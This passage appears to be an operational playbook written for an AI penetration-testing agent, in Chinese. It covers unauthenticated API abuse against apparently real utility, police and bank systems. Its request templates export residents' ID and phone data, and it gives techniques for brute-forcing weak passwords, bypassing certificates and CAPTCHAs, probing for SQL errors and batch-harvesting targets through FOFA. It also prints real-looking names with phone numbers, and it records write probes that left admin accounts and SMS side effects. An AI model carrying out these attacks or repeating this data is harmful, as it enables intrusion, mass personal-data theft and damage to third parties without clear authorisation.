/api/jzrd/role.ashx {method:GetUser, company:<公司名>} → 公司人员 (同源不同分发)\n  ```\n- **手机号 userid**: 人员接口 userid 常直接是手机号 (13166626021陈启/15524201900宫哲/13940440997朱艳莉) =\n  员工实名手机号面 — 人员数据枚举时 userid 含手机号直接收\n- **app.js URL 变量 = 端点金矿**: 老系统 app.js 顶部 `var xxxUrl = \"https://...\"` 一个变量一个端点\n  (ajaxUrl/jkdkUrl/memberUrl/posUrl/roleUrl/answerUrl/companylistUrl/powerCompany/powerUser/titxUrl/testUrl(内网IP))\n  — 正则 `var \\w+Url\\s*=\\s*[\"'][^\"']+[\"']` 一次全出; 每个端点 GET+POST 双路试 (companylistUrl 的\n  NorthsoftCoreService.ashx {method:companylist} → 城市→公司树 + 每公司支付渠道开关 IsOpen/WeiXin/Alipay_DMF/YinLian/B2B)\n- 反面经验: querycustomer 的 company 参数**不生效** (固定返回辽宁 TopN 面) — 参数不生效的接口别恋战,\n  换全量列表接口 (BankManage/CompanyList / NorthsoftCoreService companylist)\n- <客户域名> (短信域真实登录域): login.ashx {method:CheckUser, username, password} 弱口令\n  test/test 登录成功 (userid=1 辽宁北软测试) 但后台接口需 ASP.NET 会话 cookie — 弱口令命中但接口墙, 如实分层

**police.ashx 完整数据面 + exportinfo 导出接口 (2026-08-10 复测补漏, CRITICAL)**:
- queryregisteruser 的参数名是 **phonenum** (不是 phone/mobile — 7-24 历史报告给出, 盲测猜错参数全空)
- **exportinfo1 未授权导出用户 Excel (重大补漏)**: 报告里有、盲测漏掉的面:
  ```
  POST /handler/police.ashx {method:"exportinfo1", companyname:"<公司精确名>", roomids:"1,2,3"}
  → 返回生成文件 URL: http://<客户域名>/downloadexcel/<时间戳>.xls (直接可下载)
  → Excel 内容: 房间/身份证/未缴费年度/网点 + 户主姓名 + 手机号 (李勃/曹艳/13514267652 实测 5KB)
  → exportinfo2(openid 导出)/exportinfo3(phonenum 导出) 空返回; exportinfo1 最有效
  → 生成文件 URL 可遍历重下 (downloadexcel/ 时间戳命名)
  ```
- police.ashx 已确认未授权面全图: queryweixinuser(空参=全量) / querycustomer(TopN 控公司数) /
  queryregisteruser(phonenum) / exportinfo1(导出 Excel) — 6 method 中 4 个有数据面

**复测对照基线 — 历史质检报告补漏 (2026-08-10 用户"找7月24日md文档"驱动)**:
- 项目有历史质检报告 (如 `Desktop\BAOGAO\0724\报告\渗透测试报告_<客户域名>.md`
  下午 3-6 点质检版) — **进场先找历史报告对照**: glob `Desktop/BAOGAO/*/报告/*.md` +
  文件名含目标域, 修改时间筛目标日期
- 对照表打法: 报告每条发现 → 今天复现/补测 → **报告里的接口参数直接照抄**
  (exportinfo1-3 / phonenum / banks.json / scanqrcodelogin APPID 全来自报告)
- 报告价值: ① 参数名免猜 (queryregisteruser phonenum — 盲测 phone/mobile/tel 全错) ② 接口清单
  补盲区 (exportinfo1 导出/banks.json/scanqrcodelogin.ashx APPID wx897920e9541f95f0) ③ 复现验证
  修复状态 (未修复且数据增长 = 业务在用, 别拿旧数量当现状)
- 附带验证: `/admin/json/banks.json` 银行 JSON 库 (60+ 银行) + scanqrcodelogin.ashx 302 微信 OAuth
  APPID 泄露 — 顺手落库

**ConfigWechat 读接口 querycompanybybusinessid (业务类型→公司矩阵, 未授权)**: ConfigWechat.ashx 不只有
微信配置 method — 从 controller.js 的 appealUrl 调用提取到读接口:
```
POST /handler/ConfigWechat.ashx {method:"querycompanybybusinessid", businessid:<1-14>, currpage, linecount}
→ {"result":0,"data":{"recordcount":253,"list":[{companyname, companyid, businessid, verifyflag, ispass}]}}
```
- businessid 1-14 逐一枚举 → 每业务类型(缴费/诉求/测温等)开通的公司 + 审核状态 (253/194/85/31/…家)
- 比 BankManage 名单多业务维度; 同理从 controller 的 URL 变量 (appealUrl) 找读 method 原样重放

**官方 C 端平台 (www.<客户域名>) — 手机号用户体系 + 三重防护止损点 (2026-08-10 用户"还有用户数据 手机号 微信id"驱动)**:
- 老系统家族最后一环: 主域(供热平台) → 短信域 → SAAS壳 → 悟空CRM → **官方便民缴费平台** (C 端居民用户)
- ASP.NET MVC + /Home/Register + /Home/Login (手机号注册/登录) + /Home/RetrievePassword (短信码找回)
- 防护三重: SM2 国密 (smcrypto/sm2.js 密码加密) + __RequestVerificationToken 防伪令牌 + 短信验证码注册
  → 明文提交无效 (回登录页), 注册/找回需真实收码 = **止损点**, 记录接口面待后续
- api.<客户域名> 跳转壳泄露: 页面注释含开发者 (Leo Zhao) + 开发路径 (test-wot-starterc 本地路径) — 顺手记入
- config.js 泄露: dzfpBZCompanys 17 家发票备注公司 id 清单 (与 1046 名单可交叉)

**command.ashx — GET ?m= 参数模式 (2026-08-10 用户"换个思路看其他参数和接口"驱动, <客户域名> 域实测)**:
- 同域独立 handler (`<客户域名>.<客户域名>/handler/command.ashx`) — app.js 只泄露 NorthsoftCoreService,
  command 靠 fuzz 大字典/用户线索发现; **教训: fuzz 字典漏功能型 handler 名 (Command/Core/Bus/Service)
  = 面盲区** (第一轮 44 名/第二轮 100 名全漏 Command; <客户域名> 域 450 路径 fuzz 确认仅 2 handler)
- **GET ?m= 参数模式 — 不是 POST method 分发!** POST {method:query/getlist} 全"解析Method失败",
  GET `?m=getbushulevel&company=<精确全名>&bushulevelname=分部` → 未授权返回公司组织架构树:
  (国能辽宁: 皇姑收费所/铁西第二收; 沈阳惠天: 横街营业厅/滑翔营业厅; 中电洲际: 供热1分部/趸售热)
- 已知 m: getbushulevel(组织树) / getbushulist(层级定义 分部/网所/热站) / companylist(公司树) /
  userinfo(需注册用户ID, 服务异常"数据访问失败") — 不填 company → "公司名不能为空" (参数必填验证)
- **公司名精确校验 (用户"注入不了 company"验证)**: company 参数注入无效(精确全名才返回数据) —
  换参数看其他接口: **bushulevelname 单引号 → SQL 错误 "关键字 'as' 附近有语法错误" = 参数进 SQL**
  (布尔/报错/时间注入全固定报错=注入被拦, 但 SQL 错误信息泄露确认, 低价值记录)
- 铁律: **接口参数模式 (GET query vs POST method 分发 vs GET+method 参数) 先看 JS 调用方式再选请求形态**,
  一种形态全灭就换另一种 (command.ashx POST 全灭 GET ?m= 直出)
- 独立遗留接口止损: `/api/Common.ashx` (需 method) 108 个常见/特定方法名全"无法找到对应的方法"且
  无 JS 引用 = 方法名无从猜测 → 止损留记录, 别无限 fuzz\n\n## 浏览器/HTTP 层通用绕过与 JS 提取速查 (2026-08-10 实测)

**⚠️ 证书错误 = bypass, 不是换目标 (用户 2026-08-10 纠正)**: 目标站证书无效/CN不匹配时,
别放弃目标 — CDP 一行绕过 (Edge :9222 已开, MCP new_page 报 net::ERR_CERT_* 同样处理):
```python
# 连错误页 tab 的 ws → 关证书校验 → 重导航 (典当行 <IP> 实测)
ws = websocket.create_connection(<tab webSocketDebuggerUrl>, timeout=10)
for method, params in [("Security.enable", {}),
                       ("Security.setIgnoreCertificateErrors", {"ignore": True}),
                       ("Page.enable", {}),
                       ("Page.navigate", {"url": "https://目标/"})]:
    ws.send(json.dumps({"id": 1, "method": method, "params": params})); time.sleep(0.3)
```

**老式 TLS 重协商 (UNSAFE_LEGACY_RENEGOTIATION_DISABLED)**: 老系统 (福建农信 <IP> 实测)
TLS 握手报 `unsafe legacy renegotiation disabled (_ssl.c:1000)` — Python 3.12 默认拒绝老式重协商:
```python
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
try:    ctx.options |= ssl.OP_LEGACY_SERVER_CONNECT
except AttributeError: ctx.options |= 0x40000  # OP_UNSAFE_LEGACY_RENEGOTIATION
# 之后 urlopen(..., context=ctx) 正常 — 再遇 502 = 后端死, 不是 TLS 问题
```

**CDP 全量 JS 提取速查 (Debugger.enable → scriptParsed → getScriptSource, 详见 chrome-hack 0.7b)**:
四架构实测提取量对比 (登录页场景):
| 架构 | 特征 | 提取 API | 备注 |
|---|---|---|---|
| Webpack/Vue2 | app.js + chunk-* | 24-44 | 预加载多, 最赚 |
| Vite/Vue3 | assets/index-*.js | 2-7 | 登录页仅 Login chunk, 需登录/触发路由二次提 |
| Next.js | _next/static/chunks (Turbopack) | 3 | 业务 API 独立 /api/v1 路由, 直接测 |
| Umi/React | umi.js + p__*.async.js | 17 | **umi.js 常泄露生产 API 地址** (baseURL/域名) |

**Umi/antd 站顺手挖后端**: umi.js 里正则 `https?://([0-9a-zA-Z.\-]+(?::\d+)?)` 常直接给出
生产 API 服务器 (盈瓴实测: 前端 <IP>:9001 → 后端 https://<客户域名>/user-server,
福建农信体系, 502 后端死但域名/架构情报到手; 前端壳+后端分离模式见 chrome-hack 0.0c)。

## Des_workflow 目标打击工具化 (2026-08-10 固化, cc/Hermes 双端共用)

> 把本 skill 的打击节奏封装成强制 MCP 工具 (记忆/文档只是软提示, 工具边界才强制 workflow)。
> mcp_server.py (desworkflow) 已加 3 工具, **改后 cc/Hermes 各自重启生效 (工具目录=会话快照)**。

```python
workflow_engage(url)   # CDP 开页 + 内存全量 JS 提取落盘 js_dump_<key> (调 chrome-hack scripts/cdp_dump_scripts.py)
workflow_test(key, out_dir="", base_url="", desjs=True)
    # 落盘 JS 提 API → 批量未授权探测 → 错误码语义分类 (405/404换方法, 428/403机制层, 401口令层, 429停)
    # desjs=True: 消费 DESJS_DIR/*_hits.txt 并入探测 (desjs 是浏览器 MCP 自动触发的 JS 提取, 开页=突破口)
    # 命中路径写 results/_jjjjjs_valid_apis.txt 兼容格式
workflow_log(target, stage, summary, evidence)
    # 四段 fact_key 落库指引: -extract / -tested / -stopped / vuln → pentrack fact_add/vuln_add
```

**jjjjjjs 已退役 (bline.py 五件套→四件套: fetch-js/route-scan/api-docs/login-surface)**:
- 原因: jjjs 的 JS 提取能力被 CDP 内存全量提取 (chrome-hack 0.7b) 完全覆盖
- 关键: **消费端全部保留** — workflow_test 接手写 `_jjjjjs_valid_apis.txt`, 下游
  _check_jjjjjjs_verify / harvest_bline / plan 三路融合无缝衔接, 管道不断
- 脚本本体 (jjjjjjjjjjjjjs.py) 保留不删, 仅从启动列表移除

**提取正则全形态 (workflow_test 增强, 模板字符串/路由参数/query 全覆盖)**:
```
["'`](/(?:api|admin|auth|django|prod-api|user|system|v1)[a-zA-Z0-9_\-./${}?=&]{2,80})["'`]
# ${id} 模板字符串、{userId} 路由参数、?page=1 query 全支持 — 旧正则 [a-zA-Z0-9_\-./] 三种全漏
# 漏掉的是未授权测试面: /api/users/{id} IDOR、?pageSize=500 全量拉取都是从这里来的
```

## FOFA 域反查批量 → pentrack 资产入库 (2026-08-12 <客户集团> KFC 实测, 一次 1000+ 资产)

**触发**: 供应链/信息收集需要把某公司业务域体系 (如 <客户域名> 内部系统域, 290 条) 全量子域落资产库。

```
1. FOFA API: GET /api/v1/search/all?key=<KEY>&qbase64=<base64(query)>&fields=host,ip,port,protocol,title&size=100&page=N
   query 例: domain="<客户域名>" / domain="<客户域名>" → size 字段给总数, 每页 100, 翻页拿全
2. ⚠️ 限速铁律: 免费 key 连续请求 → HTTP 429 Too Many Requests; 页间 ≥16s 间隔,
   一次别连拉 3+ 页; 429 后等 30s+ 再续 (同一池可复用, 见打法 12 批量分诊)
3. 批量落库走 CLI 循环 (MCP 单条太慢): python pentrack.py asset add --domain <子域> --proj <id>
   → 76 域名 5 秒全入自动 dedup; 子域从 results[].host 正则 `https?://([^:/]+)` 提取
   (Git Bash 缺失时 execute_code + subprocess 循环同样可行)
4. 事实打标: chain/<域>-internal-domain (body=域体系+核心系统+SSO链); 中间 JSON 落盘
   会话工作目录 (fofa_<域>.json) 防上下文丢失
5. 高价值子域优先探测: title 含 Grafana/JBoss/OpenResty/Login/ITSM/UEM/SSO 的 (老框架/管理面);
   title=502/403/404 记资产即可不深挖
6. 域体系情报价值: 一个业务域反查出 SSO/报销/ITSM/SafeUEM/加盟管理/学园/低代码/Grafana 全套内部系统 —
   供应链收集的域反查 (domain=) 比证书反查 (cert=) 更直接, 两者都跑
```

## 广目标作战纪律 (2026-08-10 用户纠正, 批量换批场景)

- **desjs 是浏览器 MCP 自动触发的 JS 提取工具** — agent 不手动找/运行/翻产出目录;
  浏览器里 desjs **自动打开页面 = 目标有 JS 突破口**去跟进, **没打开 = 无突破口**直接换面/换目标
- **若依系明确排除** — 安全配置普遍良好(验证码+拦截器), 无学习价值, 不耗 FOFA 配额
- **同一框架命中 3-4 单后主动换类型** (Nacos 4 单后用户: "NACOS不能体现你的水平") —
  广目标作战的价值 = 覆盖打法矩阵 (Nacos链/FastAPI六连/actuator/XXL-JOB/滑块验证码Redis答案),
  不是重复收割; 换类型 → FOFA 新 q 拿池 → 批量分诊 → 深挖 → 落库 → 再换
- 用户喊"停/复盘"立即停 (不追加请求); 单目标止损线内保持"换批→分诊→深挖→落库"循环
- **提取 ≠ 完成, 必须测到止损 (2026-08-10 用户纠正: "你只提取 不测试 是吧")**: CDP/JS 提取出 API 后
  的下一动作就是全量测试, 不允许停在"提取了 N 个 API"当成果。流程: 拼正确 baseURL/前缀 →
  空 body 422/500 差分反推参数 → JSON vs form 格式试错 → 弱口令 → token 越权枚举 → 止损判定。
  <IP> 就是这条路 (提取 4 个 API → form 登录弱口令 → IDOR 手机号) 打出的 high,
  而同一批里只提取没测的 <IP> (500 半死) / 典当行 (auth 面窄) / AIoT (RSA+验证码)
  都补测后才给结论 — 每个目标要么有实测产出要么有止损证据, 没有"提取完就划走"

## 纪律补充: 错误码语义止损 + SVG 算式验证码纯文本解题 (2026-08-10 用户两次修正定型)

### 错误码语义止损 (不再一刀切"同错误码3连即停"——用户纠正: 405该换方法不是停)

| 错误码 | 语义 | 动作 |
|---|---|---|
| 405 / 404 | 接口存在但形态不对 | **换方法**(GET↔POST↔PUT)或换路径变体, 不停 |
| 401 "密码错误" | 口令层(账号已确认存在) | 继续爆破, ≤5轮/5分钟兜底 |
| 428 / 403"安全验证失败"类 | 机制层卡死(验证码/CSRF/防刷) | **3连即停**, 转分析JS/响应差异 |
| 429 / "登录尝试过多请15分钟后再试" | 频率限制 | **立即停**等冷却, 别硬撞 |

**先分析后批量**: 爆破前先手动打1-2发完整对比响应(参数校验/CSRF/captcha语义), 机制确认通了才上字典。
机制没通就批量 = 拿错误请求刷屏 (<客户公司> CSRF 未识别就连打7轮触发15分钟锁定, 教训)。

### 止损前穷尽 4 面 — "封死"是单面的临时状态, 不是目标属性 (2026-08-10 用户"止损策略有大问题"纠正)

> <客户域名> 教训: weixinservice 182 method 全 result:-1 差点判"封死"止损, 实际后面还有
> 2 个 CRITICAL (RechargeMoney 资金数据 + police 25854 用户)。三次用户纠正 (路由守卫/持久化/止损)
> 全部发生在"准备止损"的节点上 — 止损不是当前路径的即兴反应, 是面穷尽后的判断。

```
止损前必须穷尽 4 面:
  ① 主接口面     (主 weixinservice 类, method 全集逐个测)
  ② 独立端点面   (RechargeMoney/police/ConfigQyWechat/BankManage — 从 controller.js+services.js URL 常量全量提取)
  ③ 后台状态面   (前端守卫绕过 + storage 持久化 → 后台页自动渲染的接口=清单外真实业务面)
  ④ 旁路面       (desjs 历史产出 / gongan公安版等变体后台 / 兄弟域 newsms/customer/nscrm / 死域直连)

止损信号 = 机制墙(428/403验证类3连/429锁定) AND 4面全部探测过
统一错误码(result:-1/401) = 换面探测信号, 不是止损信号
"封死"只描述当前面, 不描述目标 — 每次想止损先问: 4 面都试了吗? 还有没有独立端点没测?
```

### SVG 算式验证码纯文本解题 (非OCR! 2026-08-10 <客户公司>实测)

**现象**: 部分自研系统(Next.js)验证码接口返回 `{"captchaId":"...","question":"2 * 11 = ?","svg":"<svg...>"}`
——question 是**纯文本算式**, 正则提取数字+运算符直接求解即可。**这不属于 OCR**(OCR 铁律针对图片识别,
算术验证码若依 math 那种 ddddocr 低识别率的才是止损点; 纯文本 question 字段 = 免费解题)。

```python
m = re.search(r'([\d.]+)\s*([+\-×x*/])\s*([\d.]+)', q)
ans = {"+": a+c, "-": a-c, "×": a*c, "x": a*c, "*": a*c, "/": a/c}[op]
# 登录 body: {"username","password","captchaId","captchaCode": str(int(ans))}
```

**⚠️ 同站可能叠 CSRF 校验 (<客户公司>实测)**: 答案对仍 403 "安全验证失败" = 还有 CSRF 层 —
前端 JS 里找: cookie `csrf_token` 必须匹配页面变量, 请求带 `X-CSRF-Token` 头, 参数名可能是
`captchaCode` 不是 `captcha`。**先翻前端 JS 确认完整参数链再打**, 避免"答案对仍403"空转;
连续 403 后触发 429 锁定 = 立即停等 15 分钟, 这单止损。

## 纪律补充: 模型 API 限流时爆破改主线程串行 (2026-08-09 实测)

- **症状**: 派多个爆破子 agent 并行 → 子 agent 全部因 `HTTP 429 "该卡密并发请求过多"` 中断
  (DeepSeek 中转 API 按并发限流, 不是按总量)
- **判定**: auth.json credential_pool 里 last_status=exhausted + 429 = 并发超限
- **对策**: 主线程自身请求正常 (单路不超限) → 小字典爆破 (≤60 组) 直接主线程串行跑,
  0.3-0.5s 间隔, 2 分钟内出结果, 在止损线内 (实测 <IP> 第 2 组 admin/admin 即命中)
- **禁止**: 限流期间继续派子 agent (必挂); 大字典串行 (太慢) — 先小字典探, 无果再等限流恢复

## 写操作副作用纪律 (2026-08-09 实测教训)

验证 admin/add、sms/send 等**写接口**会产生真实副作用 (实测: 创建了 probe_tmp 管理员残留、
发送了测试短信)。原则:
- 优先验证只读接口; 写接口验证"可达性" (200 vs 401/404) 即可, 破坏性操作不做
- 若已产生副作用: 尝试清理 (查 delete 接口), 清不掉就**如实落库注明残留**, 不假装无影响
- 靶场无删除接口时 (probe_tmp 残留), 报告里标注"验证产生的测试账号"

**⚠️ pentrack MCP 落库必须显式传 project_id (2026-08-09 <客户公司>案例实测教训)**:
- pentrack MCP 是**共享服务端**, "当前项目"会被任意并行 agent 的 project_create/project_select
  随时切走 → 无 project_id 的写入(asset/vuln/fact/chain/report)全部落进**别人的项目**,
  而自己的项目是空的(本例误入 292b90e75217, 自己项目 d9ffcc1e835b 空)
- 铁律: 所有 `mcp__pentrack_*` 写操作一律显式带 `project_id=<自己的项目id>`, 禁止依赖缺省值;
  写完后 `report_generate(project_id=..., template="full")` 核对风险统计/漏洞数落在自己项目
- **⚠️ platform-vuln 与 pentrack 是两套 project_id (2026-08-12 实测)**: `record_vulnerability` 的
  project_id 是**平台项目 ID** (形如 d7e769d7-810b-...); pentrack MCP 的 fact_add 用的是
  **pentrack 内部项目 ID** (形如 7719f60817ce, 在 project_list 里) — 互不通用! 把平台 ID 传给
  fact_add → 报 "项目不存在: <id>"。处置: 先 `project_list` 找 pentrack 侧项目 (常按目标名命名如
  "172.20.10.3容器靶场"), `project_select` 切过去再写 fact; asset_batch_add 两者都可能接受,
  以 fact_add 报错为准确认该用哪套 ID
- 污染清理不对称: asset_delete/vuln_delete 可按 id 删;**fact/chain 节点/边无删除工具**,
  写错项目只能留残留 → 写前必带 project_id 是唯一防线

## 复验纪律: 目标服务下线判定 (2026-08-09 实测)

复验历史漏洞时目标连接被拒 ≠ 直接报告失败, 走三步证据链后再下结论:
1. **公网 sanity 对照**: 同机 GET baidu.com=200 排除本机网络问题 (env 无代理时)
2. **端口扫描 + banner**: 常见端口 TCP connect_ex 探测 + 22 banner (SSH-2.0-OpenSSH_x Ubuntu 版本串) 确认主机存活
3. **Linux socket 错误语义**: ECONNREFUSED (111) = RST, 端口无监听但主机活着; EAGAIN/无响应 = 防火墙过滤/黑洞 (SYN 无响应); ETIMEDOUT (110) = 超时。21 OPEN 但 banner 超时 = 放行 SYN 或服务异常, 不深究
3b. **宝塔/按 Host 分站反例 (2026-08-09 <客户域名> 实测)**: 前端裸 IP 返回 nginx 默认页 "没有找到站点" (Last-Modified 2017 特征) **≠ 前端下线** — 宝塔面板按 Host 头分发虚拟主机, 裸 IP 无绑定站点才显示默认页。处置: 枚举 Host 头 (`Host: www.域名` / `admin.域名` / `api.域名` 等子域变体) 再判存活; 实测 <IP> 裸 IP=默认页, `Host: <客户域名>`=管理后台 Vue SPA, `Host: <客户域名>`=H5 壳。别拿默认页当"前端下线"证据
4. **如实落库**: 历史已验证漏洞标注 "08-02 已验证 + 复验时点服务下线", status 保持 open 并注明无法区分 '已修复' 与 '临时下线'; 服务不可达时不做写操作验证, 不伪造复验结果 (200 OK 只能来自真实响应)

## 兜底判定

- **SPA 壳**: 所有路径 (含 /api/* /health) 被 nginx 泛解析返回 index.html = 无真实后端 → 剔除不投入
- 判定法: 看响应 Content-Type (text/html) + body 开头是 `<!DOCTYPE html>`; 前端 response.json() 必失败
- **SPA 壳下 fetch JS 也被劫持 → 用 performance API 找真实 chunk URL (2026-08-12 实测)**:
  路径式 fetch (`fetch('/assets/index-xxx.js')`) 在 SPA 壳下同样返回 index.html — 真实 JS 在
  **根路径**而非子路径下加载。用浏览器内存拿真实资源地址:
  ```js
  performance.getEntriesByType('resource').map(r => r.name).filter(n => n.includes('assets'))
  // 或 document.querySelectorAll('script[src]') → 真实域名根路径下的 app.js/chunk
  ```
  例: 投诉平台 /complaint/ 下所有 fetch 都回 HTML, 但 performance 显示真实主 chunk 是
  https://host/assets/index-*.js (根路径) — 从它提取 API 才有效; 同理 axios baseURL
  (`"/"+PROJECT_NAME+"/rest"`) 拼接规则也在主 chunk 里, 正则 `baseURL.{0,80}` 一次拿前缀
- openapi 里没有但前端 JS 调用的接口 = 隐藏接口, 重点测

## 纪律

- 异步任务轮询产出文件, 不 sleep 干等 (用户铁律)
- 子 agent 任务书假设验证先行 (模板见 pentest-discipline skill)
- 证据即时落库 findings → 收尾统一 INDEX (pentest-discipline skill)

## 参考

- `references/range-case-intranet.md` — 本次实战完整攻击链/flag/复现细节
- `references/range-case-mobile-hotspot.md` — 容器靶场 12 漏洞 + actuator/shiro 分析路径 + JWT 跨平台
- `references/range-case-qiandu.md` — <客户公司>容器编排 API 无认证链(创建容器→RDP凭据→DELETE)
- `references/range-case-hazard-system.md` — 隐患整改系统 Cookie 会话认证链(无密码登录→越权读全量→静态资源未授权)
- `references/range-case-office-lease.md` — 写字楼租赁弱口令链: 登录成功≠有鉴权, 无会话直测发现全接口裸奔+明文密码(未授权访问 critical)
- `references/range-<客户域名>-shared-device-saas-case.md` — 共享设备SaaS ThinkPHP 5 模块化 (commonapi/agentapi): 错误差分指纹 + 前端 JS 提取真实路径 + 配置泄露/登录无锁定复验 + 宝塔 Host 分站
- `references/synology-dsm-recon.md` — 群晖 DSM 远程识别(webman/application-name/SYNO.API.Info)与登录验证(auth.cgi 错误码 103 语义、花生壳仅开 80)
- `references/gin-vue-admin-login-chain-case.md` — gva 登录链路实测: 指纹三连、/api/base/login 响应形状、验证码闸门验证、止损判据
- `references/range-nacos-ruoyi-fofa-batch-20260809.md` — Nacos 未授权→默认口令→配置凭据 dump 全链(请求/响应样例+凭据清单) + 若依登录墙分诊 6 目标 + 算术验证码止损 + 模型 API 限流时主线程串行爆破
- `references/range-case-springblade.md` — SpringBlade 未授权读写实战: JS 提取业务 API 全集→blade-desk permitAll 残留 (7读2写含PII+OSS桶) + 参数校验先于鉴权误判陷阱 + 测试残留处置
- `references/range-nacos-pigx-customer-20260810.md` — Nacos 批量→未授权→默认口令→pigx 配置凭据 dump→MySQL/Redis 直连验证→滑块验证码 Redis 答案逆向 (<客户公司>, 登录链未完全打通)
- `references/range-nacos-fastapi-batch-20260810.md` — 广目标批量实录: Nacos 90目标4单(3 critical/1 high) + FastAPI 30+目标3单(医疗97254患者critical/气象high) + 晶澳actuator + PII分级 + 节奏纪律
- `references/range-nextjs-batch-20260810.md` — Next.js 池 5/5 命中实录: 架构分型(App/Pages Router/Turbopack/Umi) + 商机管理系统后端无鉴权 critical 完整复现(users bcrypt→弱口令→token=user id) + 前端壳→真实后端域名挖取 + <客户公司> CSRF/验证码止损
- `references/range-qy-<客户域名>-angular-ashx-20260810.md` — Angular/ASHX method 分发老系统: 182 method 提取 → 旁路 ConfigQyWechat 未授权读写(HIGH) → 路由守卫绕过 → RechargeMoney.ashx 资金数据未授权(CRITICAL) + 写接口副作用如实记录

---

## 参考文档

本技能 `references/` 下的补充文档:

- [range-xrlib-panxiang-unauth-api-case.md](references/range-xrlib-panxiang-unauth-api-case.md) — XR云库 <客户域名> 未授权 API 链实测 (2026-08-09)
- [xxljob-frontend-shell-split-20260810.md](references/xxljob-frontend-shell-split-20260810.md) — XXL-JOB 批量分诊 + 前端壳/后端分离识别 (2026-08-10 实战)
